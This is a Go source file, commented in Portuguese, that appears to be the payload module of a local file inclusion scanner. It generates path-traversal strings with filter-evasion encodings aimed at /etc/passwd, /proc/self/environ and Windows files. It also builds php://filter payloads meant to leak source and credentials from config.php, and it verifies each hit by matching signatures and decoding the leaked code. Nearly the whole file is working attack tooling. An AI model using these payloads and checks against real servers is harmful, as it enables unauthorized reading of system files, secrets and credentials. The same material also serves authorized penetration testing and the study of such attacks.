package main

import (
	"encoding/base64"
	"fmt"
	"math/rand"
	"regexp"
	"strings"
)

type payload struct {
	Nome  string
	Valor string
	Prova string
	Nota  string

	DaLista bool

	Prefixo string
	Filtro  bool
}

// Assinaturas FORTES: um "localhost" ou "PATH=" soltos aparecem em qualquer
// página; só confirma a leitura a linha de hosts (127.0.0.1<espaços>localhost) e
// o formato NUL-terminado do /proc/self/environ (CHAVE=valor\x00).
const (
	assHosts   = `127\.0\.0\.1\s+localhost`
	assEnviron = `PATH=[^\x00]*\x00`
)

var alvosLFI = []struct{ caminho, prova, sistema string }{
	{"etc/passwd", "root:x:", "unix"},
	{"etc/hosts", assHosts, "unix"},
	{"proc/self/environ", assEnviron, "linux"},
	{"proc/self/cmdline", "", "linux"},
	{"windows/win.ini", "for 16-bit app support", "windows"},
	{"windows/system32/drivers/etc/hosts", assHosts, "windows"},
	{"proc/self/root/etc/passwd", "root:x:", "linux"},
}

var escapes = []struct{ nome, prefixo string }{
	{"travessia simples", "../"},
	{"travessia com barra inicial", "/"},
	{"filtro que remove ../ uma vez", "....//"},
	{"strip aninhado ..././", "..././"},
	{"travessia url-encoded", "%2e%2e%2f"},
	{"travessia duplamente encoded", "%252e%252e%252f"},
	{"travessia com contrabarra", "..\\"},
}

func payloadsLFI(prof int, extras []string) []payload {
	var out []payload
	for _, a := range alvosLFI {
		for _, e := range escapes {
			for n := 1; n <= prof; n++ {
				if e.prefixo == "/" && n > 1 {
					continue
				}
				prefixo := strings.Repeat(e.prefixo, n)
				valor := prefixo + a.caminho
				if e.prefixo == "/" {
					prefixo, valor = "/", "/"+a.caminho
				}
				out = append(out, payload{
					Nome:    fmt.Sprintf("%s → %s (%d nível(is))", e.nome, a.caminho, n),
					Valor:   valor,
					Prova:   a.prova,
					Nota:    "leitura de arquivo do sistema (" + a.sistema + ")",
					Prefixo: prefixo,
				})
			}
		}
	}
	for _, alvo := range []string{"index.php", "config.php", "../config.php", "index"} {
		out = append(out, payload{
			Nome:   "php://filter (fonte em base64) de " + alvo,
			Valor:  "php://filter/convert.base64-encode/resource=" + alvo,
			Nota:   "lê o CÓDIGO em vez de executá-lo — é o caminho para credencial em config",
			Filtro: true,
		})
	}
	for _, x := range extras {
		x = strings.TrimSpace(x)
		if x == "" {
			continue
		}
		out = append(out, payload{Nome: "arquivo pedido por você: " + x, Valor: x,
			Nota: "informado em -arquivo"})
	}
	return out
}

var reB64 = regexp.MustCompile(`[A-Za-z0-9+/]{40,}={0,2}`)

func fonteEmBase64(corpo string) (string, bool) {
	for _, m := range reB64.FindAllString(corpo, 8) {
		b, err := base64.StdEncoding.DecodeString(m)
		if err != nil || len(b) < 20 {
			continue
		}
		s := string(b)
		if strings.Contains(s, "<?php") || strings.Contains(s, "<?=") ||
			strings.Contains(strings.ToLower(s), "define(") {
			return s, true
		}
	}
	return "", false
}

func marcadorNovo() string {
	const letras = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 8)
	for i := range b {
		b[i] = letras[rand.Intn(len(letras))]
	}
	return "z" + string(b)
}

type veredito struct {
	Confirmado bool
	Evidencia  string
	Extra      string
}

// bateProva casa a assinatura contra o corpo. A assinatura é tratada como regex
// (cai para substring se não compilar) e precisa ter ≥1 caractere — assinatura
// vazia nunca casa. Devolve o trecho exato que casou, para a evidência.
func bateProva(prova, corpo string) (string, bool) {
	if prova == "" || corpo == "" {
		return "", false
	}
	if re, err := regexp.Compile(prova); err == nil {
		if loc := re.FindStringIndex(corpo); loc != nil {
			return corpo[loc[0]:loc[1]], true
		}
		return "", false
	}
	if strings.Contains(corpo, prova) {
		return prova, true
	}
	return "", false
}

func avaliar(p payload, corpo string) veredito {
	if m, ok := bateProva(p.Prova, corpo); ok {
		return veredito{Confirmado: true, Evidencia: trechoAoRedor(corpo, m)}
	}
	if strings.HasPrefix(p.Valor, "php://filter") {
		if fonte, ok := fonteEmBase64(corpo); ok {
			return veredito{Confirmado: true,
				Evidencia: "resposta decodifica em base64 e contém código-fonte",
				Extra:     primeirasLinhas(fonte, 12)}
		}
	}
	if strings.Contains(p.Valor, "cmdline") && strings.Contains(corpo, "\x00") {
		for _, bin := range []string{"php", "python", "node", "java", "httpd", "nginx", "apache"} {
			if strings.Contains(strings.ToLower(corpo), bin) {
				return veredito{Confirmado: true, Evidencia: "argv do processo em /proc/self/cmdline"}
			}
		}
	}
	return veredito{}
}

func trechoAoRedor(corpo, alvo string) string {
	i := strings.Index(corpo, alvo)
	if i < 0 {
		return ""
	}
	ini := i - 60
	if ini < 0 {
		ini = 0
	}
	fim := i + len(alvo) + 60
	if fim > len(corpo) {
		fim = len(corpo)
	}
	return strings.TrimSpace(strings.ReplaceAll(corpo[ini:fim], "\n", " "))
}

func primeirasLinhas(s string, n int) string {
	linhas := strings.SplitN(s, "\n", n+1)
	if len(linhas) > n {
		linhas = linhas[:n]
	}
	return strings.Join(linhas, "\n")
}
